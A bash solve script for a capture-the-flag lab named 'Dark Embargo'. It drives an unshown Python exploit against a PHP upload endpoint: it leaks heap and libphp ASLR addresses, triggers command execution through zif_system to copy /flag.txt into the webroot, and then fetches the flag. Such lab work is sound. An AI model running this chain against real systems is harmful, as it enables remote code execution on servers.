#!/usr/bin/env bash
# Dark Embargo - php2shell Chain D end-to-end runner.
#
#   ./solve.sh [multipart-endpoint-url]
#
# Default target is the local reproduction lab (lab/build_docker.sh exposes
# 1337 -> 80).  Pass a remote lab endpoint, e.g.:
#   ./solve.sh http://154.57.164.67:35729/index.php
#
# Authorized lab / owned systems only.
set -euo pipefail

TARGET="${1:-http://127.0.0.1:1337/index.php}"
BASE=$(printf '%s' "$TARGET" | sed -E 's#^(https?://[^/]+).*#\1#')
DIR=$(cd "$(dirname "$0")" && pwd)
PY="python3 -I"
LEAK_LOG="${LEAK_LOG:-/tmp/dark-embargo-leak.log}"
FIRE_LOG="${FIRE_LOG:-/tmp/dark-embargo-fire.log}"
FLAG_OUT="${FLAG_OUT:-/tmp/dark-embargo-flag.txt}"

echo "[*] target: $TARGET"

if curl -fsS --max-time 10 "$BASE/flag.txt" -o "$FLAG_OUT" 2>/dev/null; then
  echo "[+] flag already served at $BASE/flag.txt:"
  cat "$FLAG_OUT"; echo
  exit 0
fi

echo "[*] stage 1/2: leak both ASLR bases (slow: ~65 MB upload at 128M geometry)"
echo "    log: $LEAK_LOG"
set +e
$PY "$DIR/exploit/chain_d_stock.py" \
  --url "$TARGET" --allow-remote \
  --stage leak --fill big --attempts 1 --timeout 3600 | tee "$LEAK_LOG"
LEAK_RC=${PIPESTATUS[0]}
set -e

HEAP=$(grep -o 'LEAK heap=0x[0-9a-f]*' "$LEAK_LOG" | tail -1 | cut -d= -f2 || true)
MODULE=$(grep -o 'libphp=0x[0-9a-f]*' "$LEAK_LOG" | tail -1 | cut -d= -f2 || true)

if [ "$LEAK_RC" -ne 0 ] || [ -z "${HEAP:-}" ] || [ -z "${MODULE:-}" ]; then
  echo "[!] leak failed (rc=$LEAK_RC); inspect $LEAK_LOG" >&2
  exit 1
fi
echo "[+] heap=$HEAP libphp=$MODULE"

echo "[*] stage 2/2: fire (zif_system -> 'cp /flag.txt .' -> webroot)"
echo "    log: $FIRE_LOG"
set +e
$PY "$DIR/exploit/chain_d_stock.py" \
  --url "$TARGET" --allow-remote \
  --stage fire --heap "$HEAP" --module "$MODULE" \
  --cmd 'cp /flag.txt .' --fetch /flag.txt --expect 'HTB{' \
  --attempts 3 --timeout 600 | tee "$FIRE_LOG"
FIRE_RC=${PIPESTATUS[0]}
set -e
if [ "$FIRE_RC" -ne 0 ]; then
  echo "[!] fire did not confirm the proof (rc=$FIRE_RC); fetching anyway" >&2
fi

echo "[*] fetching $BASE/flag.txt"
curl -fsS --max-time 15 "$BASE/flag.txt" | tee "$FLAG_OUT"
echo
